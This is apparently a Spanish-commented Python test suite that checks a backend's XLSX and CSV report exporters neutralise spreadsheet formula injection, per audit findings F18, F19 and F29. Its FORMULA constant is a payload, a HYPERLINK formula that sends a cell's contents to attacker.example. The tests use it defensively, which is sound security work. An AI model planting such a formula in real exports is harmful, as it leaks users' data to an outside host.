"""
Texto de usuario que empieza con = no se convierte en fórmula en las exportaciones (hallazgos F18, F19 y F29).

En XLSX se guarda como texto sin comilla visible; en CSV, que no tiene tipo de celda, se antepone una comilla.
"""

import csv
import os
import sys
import tempfile
import types
import unittest
from types import SimpleNamespace
from unittest import mock

import openpyxl

try:
    import weasyprint  # noqa: F401
except OSError:
    # macOS sin pango/gobject (brew install pango): estos tests no generan PDF
    _urls = types.ModuleType("weasyprint.urls")
    _urls.URLFetcher = type("URLFetcher", (), {})
    _weasy = types.ModuleType("weasyprint")
    _weasy.HTML, _weasy.urls = mock.MagicMock(), _urls
    sys.modules.update({"weasyprint": _weasy, "weasyprint.urls": _urls})

from backend.modules.reporte.service import ct_export, generators  # noqa: E402
from backend.modules.transaccion.functions import s3_actions  # noqa: E402,F401  (transactions <-> s3_actions)
from backend.modules.transaccion.functions import transactions as trx  # noqa: E402

FORMULA = '=HYPERLINK("https://attacker.example/?d="&C2,"Ver detalle")'
TEXTOS = [FORMULA, "+56 9 1234", "-texto con guion", "@usuario", "Texto normal"]


def celdas_texto(path, hoja=None):
    """(valor, tipo) de cada celda no vacía de la hoja."""
    wb = openpyxl.load_workbook(path)
    ws = wb[hoja] if hoja else wb.active
    return [(c.value, c.data_type) for row in ws.iter_rows() for c in row if c.value is not None]


class XlsxCase(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        patcher = mock.patch.object(generators, "TMP_DIR", self.tmp.name)
        patcher.start()
        self.addCleanup(patcher.stop)

    def path(self, nombre):
        return os.path.join(self.tmp.name, nombre)

    def assertTextoSinFormula(self, celdas):
        valores = dict(celdas)
        for texto in TEXTOS:
            self.assertIn(texto, valores, texto)  # sin comilla agregada
            self.assertEqual(valores[texto], "s", texto)  # texto, no fórmula
        self.assertFalse(any(v.startswith("'") for v, _ in celdas if isinstance(v, str)))


class GeneratorsXlsxTest(XlsxCase):
    def test_xlsx_report_generator(self):
        proveedor = SimpleNamespace(get_data=lambda: [{"nombre": t} for t in TEXTOS])
        generators.XLSXReportGenerator().generate_report(output_file="r.xlsx", data_provider=proveedor)
        self.assertTextoSinFormula(celdas_texto(self.path("r.xlsx")))

    def test_xlsx_custom(self):
        item = {
            "data": [{"nombre": t} for t in TEXTOS],
            "orden": None,
            "ordenar": False,
            "renombrar": False,
            "columna_no_cosideradas": [],
            "nombre_hoja": "Hoja",
        }
        proveedor = SimpleNamespace(get_data=lambda: [item])
        generators.XLSXCustom().generate_report(output_file="c.xlsx", data_provider=proveedor)
        self.assertTextoSinFormula(celdas_texto(self.path("c.xlsx"), "Hoja"))

    def test_dti_openpyxl(self):
        # openpyxl no tiene strings_to_formulas: las celdas escritas se fuerzan a texto
        resumen = [None, FORMULA, "Servicio"]
        nomina = {i: {"nombre": t} for i, t in enumerate(TEXTOS)}
        proveedor = SimpleNamespace(get_data=lambda: [resumen, nomina], sheets=("Resumen", "Nomina"))
        generators.DTIReportGenerator().generate_report(output_file="d.xlsx", data_provider=proveedor)
        self.assertIn((FORMULA, "s"), celdas_texto(self.path("d.xlsx"), "Resumen"))
        self.assertTextoSinFormula(celdas_texto(self.path("d.xlsx"), "Nomina"))


class GeneratorsCsvTest(XlsxCase):
    def leer(self, nombre):
        with open(self.path(nombre), encoding="utf-8", newline="") as f:
            return [fila[0] for fila in csv.reader(f)][1:]

    def test_csv_report_generator(self):
        proveedor = SimpleNamespace(get_data=lambda: [{"nombre": t} for t in TEXTOS])
        generators.CSVReportGenerator().generate_report(output_file="r.csv", data_provider=proveedor)
        self.assertEqual(self.leer("r.csv"), ["'" + t for t in TEXTOS[:4]] + ["Texto normal"])

    def test_csv_custom(self):
        item = {
            "data": [{"nombre": t} for t in TEXTOS],
            "orden": None,
            "ordenar": False,
            "renombrar": False,
            "columna_no_cosideradas": [],
        }
        proveedor = SimpleNamespace(get_data=lambda: [item])
        generators.CSVCustom().generate_report(output_file="c.csv", data_provider=proveedor)
        self.assertEqual(self.leer("c.csv"), ["'" + t for t in TEXTOS[:4]] + ["Texto normal"])


class CtExportTest(XlsxCase):
    ROWS = [{"nombre_registro": t, "total": 3} for t in TEXTOS]

    def test_xlsx_streaming(self):
        ct_export._write_xlsx(self.path("ct.xlsx"), ["Nombre", "Total"], ["nombre_registro", "total"], self.ROWS)
        self.assertTextoSinFormula(celdas_texto(self.path("ct.xlsx"), "Transacciones"))

    def test_csv_streaming(self):
        ct_export._write_csv(self.path("ct.csv"), ["Nombre", "Total"], ["nombre_registro", "total"], self.ROWS)
        with open(self.path("ct.csv"), encoding="utf-8", newline="") as f:
            nombres = [fila[0] for fila in csv.reader(f)][1:]
        self.assertEqual(nombres, ["'" + t for t in TEXTOS[:4]] + ["Texto normal"])

    def test_cell_conserva_tipos(self):
        self.assertEqual(ct_export._cell(b"=x"), "=x")
        self.assertEqual(ct_export._cell(FORMULA), FORMULA)
        self.assertEqual(ct_export._csv_cell(b"=x"), "'=x")
        self.assertEqual(ct_export._csv_cell(5), 5)


class PlantillaTransaccionesTest(unittest.TestCase):
    """F29 (fórmula en la plantilla descargable) y F31 (sin archivo compartido en disco)."""

    def generar(self):
        etiquetas = [{"codigo_procedimiento": "AP-1", "nombre_procedimiento": FORMULA, "canal": "Presencial"}]
        datos = [{"codigo_procedimiento": "AP-1", "mes": 1, "cantidad": 5, "canal": "Presencial"}]
        meses = {"id": [1, 2], "nombre": ["Enero", "Febrero"]}
        cwd = os.getcwd()
        with tempfile.TemporaryDirectory() as tmp:
            os.chdir(tmp)
            try:
                with (
                    mock.patch.object(trx.Transactions, "count_procedures", return_value=1),
                    mock.patch.object(trx.Transactions, "transactions_data", return_value=(etiquetas, datos)),
                    mock.patch.object(
                        trx.Transactions, "genera_meses_ordenados_transacciones", side_effect=lambda tipo: meses[tipo]
                    ),
                    mock.patch.object(trx.s3_actions, "put_s3_object") as subir,
                ):
                    self.assertTrue(trx.Transactions().generate_transactions_file(30, 11111111))
                archivos = os.listdir(tmp)
            finally:
                os.chdir(cwd)
        return subir.call_args.args, archivos

    def test_no_escribe_en_el_directorio_de_trabajo(self):
        (_, _, prefijo, nombre), archivos = self.generar()
        self.assertEqual(archivos, [])
        self.assertEqual((prefijo, nombre), ("transacciones/descargas/30", "transacciones.xlsx"))

    def test_nombre_del_procedimiento_queda_como_texto(self):
        (contenido, *_), _ = self.generar()
        with tempfile.NamedTemporaryFile(suffix=".xlsx") as f:
            f.write(contenido)
            f.flush()
            self.assertIn((FORMULA, "s"), celdas_texto(f.name))


if __name__ == "__main__":
    unittest.main()
